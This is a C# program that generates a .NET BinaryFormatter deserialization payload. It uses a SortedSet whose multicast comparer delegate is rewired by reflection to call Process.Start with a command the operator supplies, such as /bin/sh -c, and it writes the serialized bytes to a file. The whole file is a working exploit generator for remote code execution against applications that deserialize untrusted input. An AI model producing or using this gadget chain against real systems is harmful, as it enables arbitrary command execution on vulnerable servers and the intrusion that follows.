using System;
using System.Collections.Generic;
using System.Diagnostics;
using System.IO;
using System.Reflection;
using System.Runtime.Serialization.Formatters.Binary;

class GadgetGen2 {
    static void Main(string[] args) {
        string fileName = args[0];      // lexically LARGER (e.g. /bin/sh)
        string arguments = args[1];     // lexically SMALLER (e.g. -c ...)
        string outFile = args[2];

        Delegate da = new Comparison<string>(String.Compare);
        Comparison<string> d = (Comparison<string>)MulticastDelegate.Combine(da, da);
        IComparer<string> comp = Comparer<string>.Create(d);
        SortedSet<string> set = new SortedSet<string>(comp);
        set.Add(fileName);
        set.Add(arguments);

        FieldInfo fi = typeof(MulticastDelegate).GetField("_invocationList", BindingFlags.NonPublic | BindingFlags.Instance)
                      ?? typeof(MulticastDelegate).GetField("delegates", BindingFlags.NonPublic | BindingFlags.Instance);
        if (fi == null) { Console.WriteLine("[-] no invocation list field found"); return; }
        Console.WriteLine("[*] field: " + fi.Name);
        Delegate[] invoke_list = d.GetInvocationList();
        invoke_list[1] = new Func<string, string, Process>(Process.Start);
        fi.SetValue(d, invoke_list);

        var bf = new BinaryFormatter();
        byte[] payload;
        using (var ms = new MemoryStream()) {
            bf.Serialize(ms, set);
            payload = ms.ToArray();
        }
        File.WriteAllBytes(outFile, payload);
        Console.WriteLine("[+] payload written: " + outFile + " (" + payload.Length + " bytes)");
    }
}
